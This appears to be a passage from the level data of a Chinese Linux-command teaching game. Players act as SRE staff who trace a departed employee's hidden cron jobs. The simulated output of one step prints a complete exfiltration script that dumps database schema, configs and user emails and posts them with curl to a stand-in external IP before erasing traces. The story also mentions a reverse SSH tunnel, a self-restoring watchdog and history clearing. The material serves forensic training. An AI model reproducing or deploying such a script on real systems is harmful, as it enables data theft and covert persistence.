        npc: 'zhang',
        text: '你看最下面那段注释了吗？！"Day 90. If no one fixes the sync issue by then, this will auto-enable. You\'ve been warned. --W"——老王留了一个 90 天的倒计时！他离职是 11 月 30 号，90 天后就是 2 月底...我们得赶紧处理！',
      },
      errorFeedback: {
        generic: 'crontab -l 可以列出当前系统的所有定时任务。-l 是 list 的意思。',
      },
    },

    // --- 步骤 3: cat 查看关键脚本内容 (REUSED) ---
    {
      id: 3,
      objective: '查看 data_collector.sh 的内容，搞清楚它在做什么',
      correctAnswers: [
        { command: 'cat', requiredArgs: ['/home/wang/tools/data_collector.sh'] },
        { command: 'cat', requiredArgs: ['data_collector.sh'] },
        // 也接受 less / head / tail
        { command: 'head', requiredArgs: ['/home/wang/tools/data_collector.sh'] },
        { command: 'tail', requiredArgs: ['/home/wang/tools/data_collector.sh'] },
      ],
      outputs: {
        'default':
          '#!/bin/bash\n'
          + '# Data collector - scheduled task\n'
          + '# Author: wang\n'
          + '# Created: 2023-10-01\n'
          + '# schedule: 0 */6 * * * (every 6 hours)\n'
          + '# cron: 0 */6 * * *\n'
          + '#\n'
          + '# 采集系统关键数据并发送到 relay\n'
          + '\n'
          + 'RELAY="203.0.113.42"\n'
          + 'COLLECT_DIR="/tmp/.wang_collect"\n'
          + '\n'
          + 'mkdir -p $COLLECT_DIR\n'
          + '\n'
          + '# 采集数据库 schema\n'
          + 'mysqldump --no-data cloudpioneer_prod > $COLLECT_DIR/schema.sql 2>/dev/null\n'
          + '\n'
          + '# 采集配置文件\n'
          + 'cp /home/sre/project/config/*.conf $COLLECT_DIR/ 2>/dev/null\n'
          + '\n'
          + '# 采集用户列表\n'
          + 'mysql -e "SELECT id,username,email FROM users" cloudpioneer_prod > $COLLECT_DIR/users.csv 2>/dev/null\n'
          + '\n'
          + '# 打包发送到 relay\n'
          + 'tar czf /tmp/.wang_data.tar.gz -C $COLLECT_DIR . 2>/dev/null\n'
          + 'curl -s -X POST http://$RELAY:4444/api/collect \\\n'
          + '  -F "data=@/tmp/.wang_data.tar.gz" > /dev/null 2>&1\n'
          + '\n'
          + '# 清理痕迹\n'
          + 'rm -rf $COLLECT_DIR /tmp/.wang_data.tar.gz',
      },
      reusedCommands: {
        'cat': '查看文件完整内容（第一章已学）',
        'head': '查看文件开头（第一章已学）',
      },
      successFeedback: {
        npc: 'zhang',
        text: '天啊...这个脚本在干什么？！采集数据库 schema、复制配置文件、导出用户列表，然后打包发到 203.0.113.42？！还"清理痕迹"？这不就是数据外泄吗！老王到底在搞什么名堂！',
      },
      errorFeedback: {
        generic: '用 cat 查看 data_collector.sh 的内容。路径是 /home/wang/tools/data_collector.sh。',
      },
    },

    // --- 步骤 4: find -mtime -90 找最近修改的文件 (NEW) ---
    {
      id: 4,
      objective: '找出最近 90 天内被修改过的文件——可能是老王离职前最后动过的',
      correctAnswers: [
        { command: 'find', requiredArgs: ['.', '-mtime', '-90'] },
        { command: 'find', requiredArgs: ['/', '-mtime', '-90'] },
        { command: 'find', requiredArgs: ['/home', '-mtime', '-90'] },
        // 也接受组合 -name "*.sh" -mtime -90
        { command: 'find', fullPattern: /find\s+[.\/]\S*\s+.*-mtime\s+-90/ },
      ],
      outputs: {
        // 只显示与剧情相关的文件，按修改时间降序呈现
        'default':
          './project/logs/app.log                    (Jan 15)\n'
          + './project/logs/cron.log                   (Jan 15)\n'
          + './project/logs/sync.log                   (Jan 15)\n'
          + './project/logs/system_monitor.log          (Jan 15)\n'
          + './project/config/sync.conf                (Nov 28)\n'
          + '/home/wang/notes.txt                      (Nov 30)\n'
          + '/home/wang/.bash_history                  (Nov 30)\n'
          + '/home/wang/tools/data_collector.sh        (Nov 25)\n'
          + '/home/wang/tools/tunnel.sh                (Nov 15)\n'
          + '/opt/scripts/wang_watchdog.sh             (Nov 20)\n'
          + '/etc/cron.d/wang-legacy                   (Nov 29)\n'
          + './project/scripts/legacy_sync.sh          (Nov 30)',
      },
      newCommands: ['find -mtime'],
      successFeedback: {
        npc: 'zhang',
        text: '老王离职日期是 11 月 30 号。你看——11 月 15 号到 30 号之间他改了一大堆东西！tunnel.sh (11/15)、wang_watchdog.sh (11/20)、data_collector.sh (11/25)、sync.conf (11/28)、wang-legacy cron (11/29)、最后一天改了 legacy_sync.sh 和 notes.txt...他离职前两周一直在部署这些东西！',
      },
      errorFeedback: {
        generic: 'find 的 -mtime 参数可以按修改时间搜索。-mtime -90 表示最近 90 天内修改过的文件。试试 find . -mtime -90',
        specific: {
          'find . -mtime 90': '-mtime 90 表示恰好 90 天前修改的文件。加减号很重要：-90 是"90 天之内"，+90 是"90 天之前"。',
        },
      },
    },

    // --- 步骤 5: which curl 定位关键命令 (NEW) ---
    {
      id: 5,
      objective: '老王的脚本都用 curl 向外发数据。用 which 看看 curl 装在哪里',
      correctAnswers: [
        { command: 'which', requiredArgs: ['curl'] },
      ],
      bonusAnswers: [
        { command: 'which', requiredArgs: ['mysql'] },
        { command: 'which', requiredArgs: ['ssh'] },
      ],
      outputs: {
        'default': '/usr/bin/curl',
        'which mysql': '/usr/bin/mysql',
        'which ssh': '/usr/bin/ssh',
      },
      newCommands: ['which'],
      successFeedback: {
        npc: 'zhang',
        text: 'curl 在 /usr/bin/curl。which 可以告诉你任何命令装在哪里。老王的脚本用 curl 往 203.0.113.42 发数据、用 mysql 导出数据库、用 ssh 开隧道...这三个工具就是他的"数据外泄三件套"。现在把所有发现整理成报告！',
      },
      errorFeedback: {
        generic: 'which 命令可以查找可执行文件的路径。试试 which curl，看看 curl 命令装在哪里。',
      },
    },

    // --- 步骤 6: 整理报告 — echo/grep/> 综合运用 (REUSED) ---
    {
      id: 6,
      objective: '把所有发现整理到报告文件 ghost_scripts_report.txt 中',
      correctAnswers: [
        // 创建报告文件（接受多种写法）
        { command: 'echo', fullPattern: /echo\s+.*>\s*.*report/ },
        // 也接受用重定向把 crontab/grep 结果写入报告
        { command: 'crontab', fullPattern: /crontab\s+-l\s*>\s*.*report/ },
        { command: 'grep', fullPattern: /grep\s+.*>\s*.*report/ },
        // 接受 find 输出到报告
        { command: 'find', fullPattern: /find\s+.*>\s*.*report/ },
      ],
      outputs: {
        'default': '',
        'cat ghost_scripts_report.txt':
          '# Ghost Scripts Report - 老王遗留脚本排查\n'
          + '# Generated: 2024-01-15 16:30\n'
          + '# Author: SRE Team\n'
          + '\n'
          + '## 发现的定时任务:\n'
          + '1. legacy_sync.sh    — 0 3 * * *   每天3点同步数据到192.168.1.100\n'
          + '2. data_collector.sh — 0 */6 * * *  每6小时采集数据发到203.0.113.42\n'
          + '3. wang_watchdog.sh  — 0 4 * * *    每天4点检查老王的脚本是否存活\n'
          + '4. monitor_cron.sh   — 0 * * * *    每小时系统状态全量dump（无署名）\n'
          + '5. tunnel.sh         — nohup 常驻   SSH反向隧道到203.0.113.42\n'
          + '\n'
          + '## 关键发现:\n'
          + '- 90天倒计时 failsafe 在 crontab 中（注释状态）\n'
          + '- 所有可疑脚本指向同一IP: 203.0.113.42\n'
          + '- data_collector.sh 在外泄数据库schema、配置文件和用户数据',
      },
      reusedCommands: {
        'echo': '输出文本（2-1 已学）',
        '>': '输出重定向（2-1 已学）',
        '>>': '追加重定向（2-1 已学）',
        'grep': '搜索结果可直接重定向到文件',
      },
      successFeedback: {
        npc: 'zhang',
        text: '报告整理好了。现在证据确凿——老王在系统里留了一整套数据外泄的自动化体系，还设了 90 天倒计时。我们必须立即上报！',
      },
      errorFeedback: {
        generic: '用 echo 和 > 创建报告文件。比如 echo "# Ghost Scripts Report" > ghost_scripts_report.txt，然后用 >> 追加更多内容。',
      },
    },
  ],

  dialogs: {
    opening: [
      { npc: 'system', text: '[CloudPioneer 内部] 紧急任务：全面排查系统定时任务和遗留脚本，形成完整清单' },
      { npc: 'zhang', text: '都坐好，听我说。前几关查出来的线索我汇总了一下——legacy_sync.sh 连接神秘 IP、monitor_cron.sh 每小时记录异常外连、192.168.1.100 疯狂访问数据导出接口...所有箭头都指向老王留下的东西。' },
      { npc: 'chen', text: '我翻了一下服务器，发现老王的个人目录 /home/wang/ 居然还在！里面还有文件。另外 /opt/scripts/ 下面也有他的脚本。' },
      { npc: 'zhang', text: '今天的任务很明确：把老王留下的定时任务全部找出来！我要一个清单！每一个脚本、每一条 cron 配置、每一个线索——一个都不能漏！' },
      { npc: 'xiaomei', text: '这是不是有点像...拆炸弹？' },
      { npc: 'zhang', text: '比拆炸弹还紧张。炸弹至少你能看见，老王的脚本分散在系统各个角落，有的还会自动恢复。今天你要综合运用前面学的所有命令——find、grep、cat、head、tail、echo、重定向...再加上几个新武器。准备好了吗？' },
    ],
    stepDialogs: {
      // 步骤 0：回顾 find -name
      0: [
        { npc: 'zhang', text: '第一步，全局扫描。用 find 找出系统里所有 .sh 脚本文件，搜索范围越大越好——老王可能把脚本藏在任何地方。' },
        { npc: 'chen', text: '我知道的有 /home/sre/project/scripts/、/home/wang/tools/、还有 /opt/scripts/。可能还有漏网之鱼。' },
      ],
      // 步骤 1：grep 组合搜索
      1: [
        { npc: 'zhang', text: '光找到脚本不够，还得知道哪些是定时跑的。搜索 cron 和 schedule 关键字，把有定时任务的脚本标记出来。' },
      ],
      // 步骤 2：引入 crontab -l
      2: [
        { npc: 'zhang', text: 'crontab 是 Linux 的定时任务管理器。cron 是"chronos"（时间）的缩写，tab 是 table（表）。crontab -l 列出当前的定时任务表。' },
        { npc: 'xiaomei', text: '就像一个时间表，告诉系统什么时候跑什么脚本？' },
        { npc: 'zhang', text: '对。格式是"分 时 日 月 周 命令"。比如 0 3 * * * 就是每天凌晨 3:00。* 号表示"每个"。特别注意注释掉的任务——有时候重要的东西藏在注释里。' },
      ],
      // 步骤 3：查看关键脚本
      3: [
        { npc: 'chen', text: 'data_collector.sh 在 cron.log 里每 6 小时出现一次，还"exported 2.3MB to relay"...先看看它到底干了什么。' },
      ],
      // 步骤 4：find -mtime 按时间搜索
      4: [
        { npc: 'zhang', text: '老王离职是 11 月 30 号，到今天不到 90 天。用 find -mtime 找出最近 90 天修改过的文件，看看他离职前都动了哪些东西。' },
        { npc: 'zhang', text: '-mtime 是 modification time（修改时间）。-mtime -90 表示修改时间在 90 天以内。加减号别搞反了：-90 是"不到 90 天"，+90 是"超过 90 天"。' },
      ],
      // 步骤 5：which 命令
      5: [
        { npc: 'zhang', text: 'which 命令告诉你一个命令装在系统的哪个位置。老王的脚本依赖 curl 向外发数据，确认一下 curl 在哪里。以后如果要封堵，得知道这些工具的路径。' },
      ],
      // 步骤 6：整理报告
      6: [
        { npc: 'zhang', text: '最后一步：把所有发现整理成报告。SRE 的原则——排查完不留记录等于没排查。用 echo 和 > 写文件，这些你在前面已经学过了。' },
        { npc: 'chen', text: '报告写好要发给安全团队和管理层。这事已经超出运维的范畴了。' },
      ],
    },
    closing: [
      { npc: 'zhang', text: '报告出来了。我来总结一下：老王在系统里留了至少 5 个自动化脚本——数据同步、数据采集、看门狗、系统监控、SSH 隧道。它们形成了一个完整的数据外泄体系。' },
      { npc: 'chen', text: '最可怕的是那个 watchdog。就算我们删掉某个脚本，它会自动从 203.0.113.42 下载恢复。这就像打地鼠一样，你打掉一个它冒出来一个。' },
      { npc: 'xiaomei', text: '还有那个 90 天倒计时...老王 11 月 30 号走的，90 天后就是 2 月底。现在是 1 月 15 号，我们还有 45 天！' },
      { npc: 'zhang', text: '但注释掉不代表安全。wang_watchdog.sh 每天检查脚本是否存活——谁知道它会不会在第 90 天自动取消注释？我们不能赌。' },
      { npc: 'chen', text: '我来理一下时间线：老王 11 月 15 号开始部署 tunnel.sh，20 号搞了 watchdog，25 号部署 data_collector，28 号改了 sync.conf 加了 failover 配置，29 号在 crontab 里埋了 failsafe，30 号最后一天改了 legacy_sync.sh 和那个 notes.txt 就走了。整整两周的"离职准备"。' },
      { npc: 'zhang', text: '这份报告我会立即上报安全团队和 CTO。这已经不是简单的运维问题了。你们今天干得很好——第二章的所有排查技能都用上了。但故事还没有结束...' },
      { npc: 'system', text: '[剧情线索更新] 老王的"幽灵脚本"体系已被发现。90 天倒计时仍在继续。203.0.113.42 的真实身份仍然未知。第三章：深入调查...' },
    ],
  },

  storyClues: [
    {
      id: 'clue-2-4-ghost-network',
      title: '幽灵脚本网络',
      content: '老王在系统中部署了一整套自动化数据外泄体系：legacy_sync.sh（每天同步）、data_collector.sh（每 6 小时采集数据库和配置）、wang_watchdog.sh（每天检查并自动恢复被删的脚本）、tunnel.sh（SSH 反向隧道后门）、monitor_cron.sh（全量系统状态监控）。所有可疑脚本的数据最终流向同一个外部 IP：203.0.113.42。',
      triggerCommand: 'crontab -l',
      hidden: false,
    },
    {
      id: 'clue-2-4-day90-failsafe',
      title: '90 天倒计时',
      content: 'crontab 中有一条被注释掉的任务，注释写着："Day 90. If no one fixes the sync issue by then, this will auto-enable. You\'ve been warned. --W"。被注释掉的命令是 data_collector.sh --failover --target=203.0.113.42:9999 --mode=full，一旦启用将以 full 模式每天向 relay 发送完整数据。老王离职日为 2023-11-30，90 天后为 2024-02-28。',
      triggerCommand: 'crontab -l',
      hidden: false,
    },
    {
      id: 'clue-2-4-wang-timeline',
      title: '老王的离职部署时间线',
      content: '通过 find -mtime 还原老王离职前两周的操作轨迹：11/15 创建 tunnel.sh（SSH 后门）→ 11/20 部署 wang_watchdog.sh（自动恢复）→ 11/25 完成 data_collector.sh（数据采集）→ 11/28 修改 sync.conf（failover 配置）→ 11/29 在 crontab 埋入 failsafe → 11/30 最后修改 legacy_sync.sh 并写下 notes.txt 离开。这是一次有计划的系统性部署。',
      triggerCommand: 'find . -mtime -90',
      hidden: false,
    },
    {
      id: 'clue-2-4-data-exfiltration',
      title: '数据外泄的完整链条',
      content: 'data_collector.sh 每 6 小时自动采集：1) 数据库 schema（mysqldump --no-data）；2) 所有配置文件（*.conf）；3) 用户列表（id, username, email）。数据被打包发送到 203.0.113.42:4444/api/collect，发送后自动清理临时文件以消除痕迹。',
      triggerCommand: 'cat /home/wang/tools/data_collector.sh',
      hidden: false,
    },
    {
      id: 'clue-2-4-self-healing',
      title: '自愈机制',
      content: 'wang_watchdog.sh 实现了脚本的"自愈"机制：每天凌晨 4 点检查 legacy_sync.sh、data_collector.sh、tunnel.sh 是否存在。任何一个被删除，watchdog 会自动从 203.0.113.42 下载恢复并赋予执行权限。同时检查 tunnel.sh 进程是否存活，不存活则自动重启。这意味着简单的删除操作无法根除这些脚本。',
      triggerCommand: 'cat /opt/scripts/wang_watchdog.sh',
      hidden: true,
    },
  ],

  easterEggs: [
    // 彩蛋 1：查看老王的 bash 历史
    {
      trigger: 'cat /home/wang/.bash_history',
      response:
        'crontab -e\n'
        + 'vim /opt/scripts/wang_watchdog.sh\n'
        + 'chmod +x /home/wang/tools/*.sh\n'
        + 'scp data_collector.sh sre@cloudpioneer-srv01:/home/wang/tools/\n'
        + 'curl -s http://203.0.113.42:4444/api/ping\n'
        + 'crontab -l\n'
        + 'echo "Day 90 failsafe configured"\n'
        + 'ssh 192.168.1.100 uptime\n'
        + 'nohup /home/wang/tools/tunnel.sh &\n'
        + 'history -c\n'
        + '\n...老王最后的操作记录！他试图用 history -c 清除历史，但 .bash_history 文件已经写盘了。',
      npcReaction: {
        npc: 'chen',
        text: '老王最后一条命令是 history -c——清除命令历史。他在抹除痕迹！但他忘了 .bash_history 文件已经写入磁盘了。看到那条 "Day 90 failsafe configured" 了吗？他是故意留的倒计时。',
      },
      achievement: 'digital-forensics',
      xpBonus: 25,
    },
    // 彩蛋 2：查看老王的笔记
    {
      trigger: 'cat /home/wang/notes.txt',
      response:
        '=== 交接备忘 ===\n'
        + '日期: 2023-11-30 (最后一天)\n'
        + '\n'
        + '该交代的都交代了，不该交代的...他们迟早会发现的。\n'
        + '\n'
        + '系统里留了几个保险...\n'
        + '90 天倒计时已经设好...\n'
        + '他们总说"别动老王的代码"，那就让代码自己动吧。\n'
        + '\n'
        + '—— W\n'
        + '\n...这不是交接备忘，这是一封宣战书。',
      npcReaction: {
        npc: 'zhang',
        text: '"他们总说别动老王的代码，那就让代码自己动吧"...他是故意的。老王对公司有怨气，离职前把整个系统变成了他的"遗产"。我现在真的很后悔当初说"别动老王的代码"。',
      },
      achievement: 'wangs-confession',
      xpBonus: 30,
    },
    // 彩蛋 3：查看 watchdog 脚本
    {
      trigger: 'cat /opt/scripts/wang_watchdog.sh',
      response:
        '#!/bin/bash\n'
        + '# Watchdog for wang\'s scripts\n'
        + '# Author: wang\n'
        + '# 如果脚本被删除，自动从 relay 下载恢复！\n'
        + '# 检查 tunnel 是否存活，不活就重启...\n'
        + '\n...这个 watchdog 会自动恢复被删除的脚本？老王把它做成了"打不死的小强"！',
      npcReaction: {
        npc: 'zhang',
        text: '自动从 relay 下载恢复...你删了它还会回来。这就是为什么之前有同事说"我明明删了那个脚本，怎么第二天又出现了"。原来是 watchdog 在偷偷恢复！',
      },
      achievement: 'immortal-scripts',
      xpBonus: 20,
    },
  ],
}
